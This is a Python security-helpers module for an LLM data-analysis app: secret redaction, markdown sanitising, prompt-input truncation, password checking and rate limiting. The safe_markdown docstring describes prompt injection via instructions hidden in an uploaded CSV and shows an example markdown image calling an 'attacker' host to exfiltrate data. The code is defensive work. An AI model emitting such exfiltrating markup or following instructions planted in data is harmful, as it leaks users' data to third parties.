"""Security helpers shared by the UI, agents and workflow.

* redact_secrets()       - scrub API keys / tokens (incl. provider-masked forms) from any text shown or logged
* safe_markdown()        - neutralise LLM-written markdown before rendering (no remote images, no links)
* untrusted()            - shorten/clean dataset values before they are placed in an LLM prompt
* check_password()       - constant-time comparison for the optional APP_PASSWORD gate
* RateLimiter            - simple sliding-window limiter (questions per session per hour)
"""
from __future__ import annotations

import hmac
import re
import threading
import time
from collections import deque

# ----------------------------------------------------------------------------- secrets
_SECRET_PATTERNS = [
    # OpenAI-style keys, including provider-masked forms such as "sk-proj-****...ysA/"
    re.compile(r"\bsk-[A-Za-z0-9_\-*./]{6,}"),
    # Bearer tokens / generic key=value secrets
    re.compile(r"(?i)\b(bearer)\s+[A-Za-z0-9._\-]{12,}"),
    re.compile(r"(?i)\b(api[_-]?key|token|secret|password|authorization)(\s*[:=]\s*)([^\s,;'\"]+)"),
]


def redact_secrets(text: str | None) -> str:
    if not text:
        return text or ""
    out = _SECRET_PATTERNS[0].sub("sk-***REDACTED***", text)
    out = _SECRET_PATTERNS[1].sub(r"\1 ***REDACTED***", out)
    out = _SECRET_PATTERNS[2].sub(r"\1\2***REDACTED***", out)
    return out


# ----------------------------------------------------------------------------- markdown from LLMs
_MD_IMAGE = re.compile(r"!\[([^\]]*)\]\([^)]*\)")
_MD_LINK = re.compile(r"\[([^\]]+)\]\(\s*([^)\s]+)[^)]*\)")
_MD_REF_DEF = re.compile(r"^\s*\[[^\]]+\]:\s*\S+.*$", re.M)
_AUTOLINK = re.compile(r"<((?:https?|ftp|mailto|javascript|data):[^>]*)>", re.I)
_RAW_HTML = re.compile(r"</?[a-zA-Z][^>]*>")


def safe_markdown(text: str | None) -> str:
    """LLM output can be steered by prompt injection (e.g. instructions hidden in the uploaded CSV).
    A markdown image like ![x](https://attacker/?d=<data>) would make the viewer's browser send data
    to a third party the moment it renders. So: drop images, turn links into plain text, strip
    autolinks/reference definitions and raw HTML tags. Ordinary formatting (bold, lists, tables) stays."""
    if not text:
        return ""
    out = _MD_IMAGE.sub(lambda m: f"[image removed: {m.group(1)}]" if m.group(1) else "[image removed]", text)
    out = _MD_LINK.sub(lambda m: f"{m.group(1)} ({m.group(2).split('?')[0][:80]})", out)
    out = _MD_REF_DEF.sub("", out)
    out = _AUTOLINK.sub(lambda m: m.group(1).split("?")[0][:80], out)
    out = _RAW_HTML.sub("", out)
    return out


# ----------------------------------------------------------------------------- data placed in prompts
_CONTROL = re.compile(r"[\x00-\x08\x0b-\x1f\x7f\u200b-\u200f\u202a-\u202e\u2066-\u2069]")


def untrusted(value: object, max_len: int = 40) -> str:
    """Dataset content shown to the LLM (sample/top values): strip control & bidi characters,
    collapse whitespace, and cut long strings so a cell cannot carry a paragraph of instructions."""
    s = _CONTROL.sub("", str(value))
    s = " ".join(s.split())
    return s if len(s) <= max_len else s[: max_len - 1] + "…"


# ----------------------------------------------------------------------------- access control
def check_password(supplied: str, expected: str) -> bool:
    return bool(expected) and hmac.compare_digest(supplied.encode("utf-8"), expected.encode("utf-8"))


class RateLimiter:
    """Allow at most `limit` events per `window_s` seconds (thread-safe)."""

    def __init__(self, limit: int, window_s: float = 3600.0) -> None:
        self.limit, self.window_s = limit, window_s
        self._events: deque[float] = deque()
        self._lock = threading.Lock()

    def _prune(self, now: float) -> None:
        while self._events and now - self._events[0] >= self.window_s:
            self._events.popleft()

    def allow(self) -> bool:
        now = time.monotonic()
        with self._lock:
            self._prune(now)
            if len(self._events) >= self.limit:
                return False
            self._events.append(now)
            return True

    def retry_after_s(self) -> int:
        now = time.monotonic()
        with self._lock:
            self._prune(now)
            if len(self._events) < self.limit:
                return 0
            return int(self.window_s - (now - self._events[0])) + 1
